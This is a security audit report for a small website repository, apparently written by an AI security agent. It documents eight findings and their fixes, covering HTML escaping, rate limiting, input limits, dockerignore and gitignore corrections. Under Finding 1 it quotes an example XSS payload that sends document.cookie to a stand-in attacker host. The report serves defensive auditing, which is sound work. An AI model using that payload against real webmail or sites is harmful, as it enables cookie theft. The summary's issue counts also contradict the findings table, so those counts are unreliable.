# Security Audit Report — JB Research Solutions

**Date:** 2026-06-25  
**Scope:** Full repository scan — source code, configuration files, CI/CD workflows, Docker build files  
**Auditor:** Copilot Security Agent

---

## Executive Summary

A full scan of this repository was performed to identify exposed secrets, API keys, and common security vulnerabilities. No plaintext secrets were found in source code. All environment-variable values are protected by **dotenvx asymmetric encryption**, meaning the private decryption keys never appear in version control.

Six issues were identified across two severity levels. Four have been **remediated in this PR**; two are **informational recommendations** requiring manual action outside the repository.

| # | Finding | Severity | Status |
|---|---------|----------|--------|
| 1 | HTML injection in outbound email template | High | ✅ Fixed |
| 2 | No rate limiting on `/api/contact` | Medium | ✅ Fixed |
| 3 | No input length validation on contact form | Medium | ✅ Fixed |
| 4 | Duplicate `dotenvx.config()` call | Low | ✅ Fixed |
| 5 | `backend/.dockerignore` missing `.env` entry | Low | ✅ Fixed |
| 6 | `.gitignore` malformed pattern | Low | ✅ Fixed |
| 7 | Unused `@emailjs/browser` frontend dependency | Informational | 📋 Recommendation |
| 8 | `.env` files tracked in git (intentional, encrypted) | Informational | 📋 Documented |

---

## Detailed Findings

### Finding 1 — HTML Injection in Outbound Email Template
**File:** `backend/server.js`  
**Severity:** High  
**Status:** ✅ Fixed

#### Description
User-supplied fields (`name`, `email`, `company`, `message`) from the contact form were interpolated directly into the HTML email body without any escaping. An attacker could submit a payload containing HTML tags or JavaScript to manipulate the email rendered in the recipient's webmail client.

**Example attack payload in the `name` field:**
```
<img src=x onerror="fetch('https://attacker.com/?c='+document.cookie)">
```

#### Impact
While this only affects the site owner's inbox (not end-user browsers), it can:
- Inject malicious links or images into received emails
- Exploit webmail clients that render JavaScript in HTML emails
- Enable phishing-style content designed to deceive the recipient

#### Remediation Applied
An `escapeHtml()` helper was added to `backend/server.js` that escapes `&`, `<`, `>`, `"`, and `'` before interpolation:

```js
const escapeHtml = (str) =>
  String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;');
```

All four user-controlled fields are now escaped before being inserted into the email template.

---

### Finding 2 — No Rate Limiting on `/api/contact`
**File:** `backend/server.js`  
**Severity:** Medium  
**Status:** ✅ Fixed

#### Description
The `/api/contact` endpoint had no rate limiting. Any IP address could submit unlimited contact-form requests, enabling:
- Email flooding / spam to the site owner's inbox
- Abuse of the free-tier Resend API (3,000 emails/month)
- Denial-of-service by exhausting the email quota

#### Remediation Applied
`express-rate-limit@8.5.2` was added as a dependency and a limiter was applied to the contact route:

```js
const contactLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,  // 15-minute window
  max: 5,                      // 5 submissions per window per IP
  standardHeaders: 'draft-7',
  legacyHeaders: false,
  message: { success: false, message: 'Too many requests. Please try again later.' }
});

app.post('/api/contact', contactLimiter, async (req, res) => { ... });
```

---

### Finding 3 — No Input Length Validation
**File:** `backend/server.js`  
**Severity:** Medium  
**Status:** ✅ Fixed

#### Description
No maximum-length constraints were enforced on any contact-form field. An attacker could submit a multi-megabyte payload to:
- Cause oversized email delivery failures or bounce issues
- Stress the server's memory when parsing large JSON bodies
- Abuse Resend's outbound email quota

#### Remediation Applied
Both a JSON body size cap and per-field string length limits were added:

```js
app.use(express.json({ limit: '10kb' }));

// Per-field limits in the handler:
name    → 100 characters
email   → 254 characters (RFC 5321 maximum)
company → 200 characters
message → 5,000 characters
```

---

### Finding 4 — Duplicate `dotenvx.config()` Call
**File:** `backend/server.js`  
**Severity:** Low  
**Status:** ✅ Fixed

#### Description
`require('@dotenvx/dotenvx').config()` was called twice at the top of `server.js`. While not a security vulnerability, the redundant call is confusing, slightly increases startup time, and can mask issues if environment loading behaviour changes in a future dotenvx version.

#### Remediation Applied
The duplicate call was removed. Only one `config()` call remains.

---

### Finding 5 — `backend/.dockerignore` Missing `.env` Entry
**File:** `backend/.dockerignore`  
**Severity:** Low  
**Status:** ✅ Fixed

#### Description
`backend/.dockerignore` excluded `.env.keys` and `.env.local` but not `.env` itself. Since `backend/Dockerfile` uses the `backend/` directory as its build context, `backend/.env` (which contains dotenvx-encrypted values) was being copied into the Docker image layer. Even though the values are encrypted, including sensitive-looking files in a container image is a bad practice that increases the risk of accidental exposure through image distribution.

#### Remediation Applied
`.env` was added to `backend/.dockerignore`:

```
.env
.env.keys
.env.local
.env.*.local
```

---

### Finding 6 — `.gitignore` Malformed Pattern
**File:** `.gitignore`  
**Severity:** Low  
**Status:** ✅ Fixed

#### Description
Line 6 of `.gitignore` contained a concatenated pattern with a missing newline:

```
.playwright-mcp/**/*playwright-report/
```

This is two separate patterns merged into one string, which only partially matches. The intended entries were:
- `.playwright-mcp/**/*` (ignore Playwright MCP session data)
- `playwright-report/` (ignore Playwright HTML report directory)

The malformed pattern meant `playwright-report/` was **not being ignored** by git. Playwright HTML reports can contain captured test screenshots, network traces, and page DOM snapshots that could inadvertently expose internal page structure or PII in test data.

#### Remediation Applied
The pattern was split into two correct entries:

```gitignore
.playwright-mcp/**/*
playwright-report/
```

---

### Finding 7 — Unused `@emailjs/browser` Dependency (Informational)
**File:** `package.json`  
**Severity:** Informational  
**Status:** 📋 Recommendation (not auto-removed)

#### Description
The frontend `package.json` includes `@emailjs/browser@^4.4.1`. This package is not imported or used anywhere in the current frontend source code (`src/`). It appears to be a leftover from an earlier email implementation that was replaced by the backend API.

#### Risk
- Unused dependencies increase the bundle's attack surface.
- EmailJS Browser is a client-side email library that, if accidentally re-introduced, would require exposing a service ID, template ID, and public key in the frontend bundle.

#### Recommended Action
Remove the dependency:
```bash
npm uninstall @emailjs/browser
```

Verify no code imports it before removal:
```bash
grep -r "@emailjs/browser" src/
```

---

### Finding 8 — `.env` Files Tracked in Git (Informational / By Design)
**Files:** `.env`, `backend/.env`  
**Severity:** Informational  
**Status:** 📋 Documented

#### Description
Both `.env` and `backend/.env` are committed to the repository and tracked by git. This is an **intentional design choice** using [dotenvx](https://dotenvx.com/docs/encryption) asymmetric encryption:

- All secret values are encrypted with the **public key** before commit.
- The **private key** (stored in `.env.keys`) is required to decrypt values at runtime and is correctly excluded from git via `.gitignore`.
- The committed public key (`DOTENV_PUBLIC_KEY`) is safe to expose — it can only encrypt, not decrypt.

#### Why This Is Safe (Current State)
As long as `.env.keys` is never committed, the encrypted values in `.env` and `backend/.env` cannot be decrypted. The current `.gitignore` correctly excludes:
- `.env.keys`
- `backend/.env.keys`

#### Ongoing Vigilance Required
This design is sound, but requires discipline:

1. **Never commit `.env.keys` or `backend/.env.keys`** — treat these like passwords.
2. **Rotate secrets immediately** if a `.env.keys` file is ever accidentally committed, even briefly.
3. Consider enabling **GitHub secret scanning** (repository Settings → Security) to alert on accidental key exposure.
4. **Private keys** should be stored in a secrets manager (e.g., Coolify environment variables, AWS Secrets Manager) and injected at deploy time — not stored on developer machines any longer than necessary.

---

## Secrets Scan Results

No plaintext secrets, API keys, or credentials were found in any tracked file. The following patterns were searched across all `*.js`, `*.jsx`, `*.ts`, `*.tsx`, `*.json`, `*.yml`, `*.yaml`, `*.md`, and `*.html` files:

- `api_key`, `apiKey`, `api-key`
- `secret`, `password`, `passwd`
- `token`, `auth`, `credential`
- `private_key`, `private-key`
- `access_key`, `bearer`

All detected matches were either:
- Encrypted dotenvx ciphertext (`encrypted:...`)
- Template placeholders (`re_xxx...`, `[YOURDOMAIN.COM]`)
- Environment variable references (`process.env.RESEND_API_KEY`)

---

## Recommended Follow-Up Actions

| Action | Owner | Priority |
|--------|-------|----------|
| Remove `@emailjs/browser` from `package.json` | Developer | Medium |
| Enable GitHub secret scanning on this repo | Repo Admin | High |
| Store `.env.keys` in a secrets manager, not on disk | Developer | High |
| Add Dependabot or Renovate for automated dependency updates | Repo Admin | Medium |
| Consider adding `helmet` middleware to the Express server for HTTP security headers | Developer | Low |

---

## Files Modified in This PR

| File | Change |
|------|--------|
| `backend/server.js` | Added `escapeHtml()`, rate limiter, input length validation; removed duplicate `config()` call |
| `backend/package.json` | Added `express-rate-limit@8.5.2` dependency |
| `backend/.dockerignore` | Added `.env` to exclusion list |
| `.gitignore` | Fixed malformed `.playwright-mcp/**/*playwright-report/` pattern |
| `docs/SECURITY_AUDIT.md` | This document |
